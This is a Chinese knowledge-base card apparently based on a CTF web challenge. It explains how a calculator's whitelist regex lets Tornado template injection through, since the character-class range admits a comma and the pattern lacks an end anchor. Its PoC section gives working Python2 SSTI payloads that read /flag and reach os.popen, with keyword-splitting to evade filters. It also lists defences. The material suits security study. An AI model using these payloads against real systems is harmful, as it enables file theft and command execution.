---
id: ctf-web-regex-charclass-range-missing-anchor-tuple-ssti
title: 计算器正则白名单 ^[0-9.]+\s*[*+-/]\s*[0-9.]+ 两处漏洞：字符类 +-/ 含逗号且未加 $ 只匹配前缀，1+1,<python> 以元组注入 Tornado 模板求值
type: scenario
domain: ctf
path: ctf/web
technique: regex-charclass-range-missing-anchor-tuple-template-injection
tags:
- ctf
- web
- python
- tornado
- ssti
- regex
- whitelist-bypass
- tuple
- code-injection
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1439
  verified_at: '2026-12-20T20:11:03+08:00'
  notes: 已对照原文与截图核对：正则、字符类范围含逗号、缺锚点、元组注入与元组回显、tornado 报错栈细节一致；已净化输出占位中的 flag 前缀
url: /docs/ctf/web/ctf-web-regex-charclass-range-missing-anchor-tuple-ssti/
draft: false
kb_aliases:
- '[*+-/] 字符类连字符范围'
- 正则缺 $ 锚点绕过
- 计算器正则绕过 SSTI
- 1+1,().__class__.__bases__
- Tornado 模板元组注入
- '{{ (1+1, python) }}'
- 正则字符类含逗号
---

## 一句话结论

一个「在线计算器」用正则 `^[0-9.]+\s*[*+-/]\s*[0-9.]+` 校验输入，通过后把输入拼进 Tornado 模板（`{{ ... }}`）求值。该正则有两处缺陷：字符类 `[*+-/]` 里的 `-` 表示范围，实际匹配 `+ , - . /`（逗号在内）；末尾没有 `$`，`re.match` 只要求前缀满足。提交 `1+1,<python 表达式>` 时 `1+1` 前缀过检，剩余部分在模板里成为 `(1+1, <python 表达式>)` 元组并被求值，可用 `().__class__.__bases__[0].__subclasses__()[40]('/flag').read()` 读文件（Python2）。

## 原理

- **校验表达式**：页面写明「只允许四则运算：`^[0-9.]+\s*[*+-/]\s*[0-9.]+`」，并留有提示语「TODO：一定要写好正则」。
- **缺陷一：字符类 `-` 构成范围**。`[*+-/]` 中 `+` 与 `/` 之间是范围（ASCII 0x2B~0x2F），实际允许的字符是 `+ , - . /`——逗号 `,` 因此也被放行。
- **缺陷二：没有 `$` 锚**。`re.match` 只从字符串开头匹配，只要前缀是「数字 + 运算符 + 数字」就通过，其后追加的任意内容（`,<python 表达式>`）不受约束。
- **求值**：校验通过后输入被拼进后台模板。原文依据报错栈（`tornado/web.py` 的 `_execute` / `prepare` 抛 `HTTPError: HTTP 404`）判断为 Tornado 模板；并推测后台把输入直接代入模板表达式位置，形如 `{{ (1+1, python语句) }}`。输入的 `1+1,<expr>` 在 Python 语法里正是一个元组 `(1+1, <expr>)`，模板对其求值并回显——页面显示 `计算成功。计算结果为 (2, '<flag 内容>\n')`。
- **读源码**：另一个 payload 用 `().__class__.__bases__[0].__subclasses__()[59].__init__.__getattribute__('fun'+'c_glo'+'bal'+'s')['lin'+'eca'+'che'].__dict__['o'+'s'].__dict__['po'+'pen']('cat ...').read()` 读取 tornado/web.py 源码；字符串被拆成多段拼接，以避开环境中可能存在的关键字过滤。
- **环境**：Python2（`__subclasses__()[40]` 即内置 `file` 类；不同小版本/依赖下标可能不同，需要枚举）。

## 触发条件

- 输入白名单正则用 `[...-...]` 范围写法（把逗号或其它符号误纳入字符类），且没有 `$`/`\Z` 锚定、用 `re.match`/`search` 做前缀匹配；
- 校验通过后，用户输入被拼进模板表达式或代码求值（本例为 Tornado 的 `{{ }}`）；
- 目标为 Python2，模板上下文能拿到 object 的任意子类。

## 利用步骤

1. 输入 `1+1` 得到结果 2；对任意不存在路径观察报错栈（`tornado/web.py` 的 `_execute`/`prepare`），确认 Python + Tornado。
2. 验证正则绕过：提交 `1+1,xxx`，仍显示「计算成功」，说明逗号来自 `[*+-/]` 的范围、后缀被忽略。
3. 读 flag：`1+1,().__class__.__bases__[0].__subclasses__()[40]('/flag').read()`。
4. 需要命令执行或源码时，枚举 `__subclasses__()` 下标（Python2 常见 40=file，59=catch_warnings 等），走 `.__init__.__getattribute__('func_globals')` → `linecache` → `os.popen(...)`；或直接读 `tornado/web.py` 确认模板拼接方式。

## PoC

```text
# 读 /flag（Python2，file 类下标 40）
1+1,().__class__.__bases__[0].__subclasses__()[40]('/flag').read()
→ 计算成功。计算结果为 (2, '<flag 内容>\n')

# 读 tornado/web.py 源码（__init__ → func_globals → linecache → os.popen）
1+1,().__class__.__bases__[0].__subclasses__()[59].__init__.__getattribute__('fun'+'c_glo'+'bal'+'s')['lin'+'eca'+'che'].__dict__['o'+'s'].__dict__['po'+'pen']('cat /usr/local/lib/python2.7/dist-packages/tornado/web.py').read()
```

## 变体与关联

- 字符类范围误伤的同类写法：`[a-z]` 实际也包含 `_`、`[`、`\`、`]`、`^`、反引号等；审计白名单正则时先把 `[x-y]` 实际覆盖的字面列出来。
- 其他「缺 `$` 锚 → 只匹配前缀」的绕过：[[ctf-misc-bash-arithmetic-array-index-sleep-blind]]、[[ctf-web-preg-match-multiline-ip-newline-command-bypass]]。
- Tornado 模板注入类卡：[[web-python-ssti-tornado-template-statement-injection-tt-utf8]]、[[web-python-ssti-tornado-import-os-system-rce]]、[[web-python-ssti-tornado-handler-request-bypass-echo]]。
- 本题与一般 SSTI 的区别在入口：必须先过正则，靠字符类里的逗号把表达式扩展成元组 `(1+1, <expr>)` 才被求值。

## 检测与防御

- 正则改用 `re.fullmatch` 或加 `$`（更好是 `\A...\Z`）锚定；字符类内的 `-` 放到开头/结尾或转义（`[*+\-/]`）。
- 计算器类功能不要用 eval / 模板求值，用 `ast.parse` 做白名单解释器，只允许数字常量与四则运算符。
- 只接受数值结果：对模板输出做类型限定（int/float），出现元组/字符串即拒绝。
- 日志与 WAF：关注 `__class__`、`__subclasses__`、`__globals__`、`popen` 等 dunder/关键字。
